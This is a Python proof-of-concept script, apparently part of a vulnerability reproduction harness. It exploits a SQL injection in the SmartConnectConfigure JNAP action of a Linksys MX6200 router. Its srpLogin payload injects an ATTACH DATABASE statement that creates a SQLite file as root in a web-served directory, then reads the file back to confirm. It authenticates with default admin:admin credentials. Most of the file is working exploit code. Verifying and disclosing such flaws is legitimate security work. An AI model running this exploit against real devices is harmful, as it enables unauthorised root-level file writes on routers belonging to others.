#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-smartconnect-sqli - JNAP nodes/smartconnect/SmartConnectConfigure
srpLogin / srpPassword SQL injection -> arbitrary SQLite file write as root
(Linksys MX6200 1.0.14.216738).

smartconnect.smartConnectConfigure passes the four string fields through
util.shellEscape into `smcdb_cli update -s SSID -p PASS -l LOGIN -a PASS`.
smcdb_cli (Lua + lsqlite3) then builds SQL with string.format:

    replace into auth (idx, login, password) values (0, '<srpLogin>', '<srpPassword>')

and runs it with db:exec() (multi-statement).  With Unconfigured smart mode
(the lab container's initial state) an authenticated caller can inject
`ATTACH DATABASE '<path>' AS p; CREATE TABLE ...; INSERT ...;` and create an
attacker-controlled SQLite database as root anywhere writable - here under the
world-served /www/ui/local/dynamic path, read back over HTTPS.

Needs: admin JNAP auth + smart mode Unconfigured (fresh device).  A fresh
container is required for each run because a successful call also switches the
device smart mode to Slave.
"""
import argparse
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target

ACTION = "nodes/smartconnect/SmartConnectConfigure"
MARKER_FILE = "rv_sqli_db"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    ap.add_argument("--https-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    https_port = args.https_port or (port + 1)
    n = nonce()
    sql_marker = "SQHELLO_" + (n or "manual")
    payload = (
        "x','y'); ATTACH DATABASE '/www/ui/local/dynamic/%s' AS p; "
        "CREATE TABLE p.t(x); INSERT INTO p.t VALUES ('%s'); --"
        % (MARKER_FILE, sql_marker)
    )
    print(f"target={args.target} host={host} http={port} https={https_port} nonce={n}")
    print(f"srpLogin={payload!r}")

    checks = Checks()

    body = {"configApSsid": "RVTestSSID", "configApPassphrase": "password1234",
            "srpLogin": payload, "srpPassword": "y"}

    st, j, _ = jnap(host, port, ACTION, body, creds=None)
    checks.add("control: no credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    bad = {"configApSsid": "", "configApPassphrase": "password1234",
           "srpLogin": "x", "srpPassword": "y"}
    st, j, _ = jnap(host, port, ACTION, bad, creds="admin:admin")
    checks.add("control: invalid SSID with credentials -> ErrorInvalidSSID (no state change)",
               (j or {}).get("result") == "ErrorInvalidSSID",
               f"result={(j or {}).get('result')}")

    st, j, txt = jnap(host, port, ACTION, body, creds="admin:admin", timeout=40)
    checks.add("trigger: SQLi srpLogin accepted -> OK",
               (j or {}).get("result") == "OK",
               f"HTTP {st} body={txt[:200]!r}")

    st, data = http_request(
        f"https://{host}:{https_port}/ui/local/dynamic/{MARKER_FILE}")
    checks.add("readback: created /www/ui/local/dynamic/%s served -> 200 with SQL marker" % MARKER_FILE,
               st == 200 and sql_marker in data,
               f"HTTP {st} bytes={len(data)} marker_found={sql_marker in data}")

    if checks.all_ok:
        finish("PASS",
               "SmartConnectConfigure srpLogin SQL injection returned OK and "
               "ATTACH DATABASE created /www/ui/local/dynamic/" + MARKER_FILE +
               " (HTTPS GET 200, contains " + sql_marker + ") as root")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
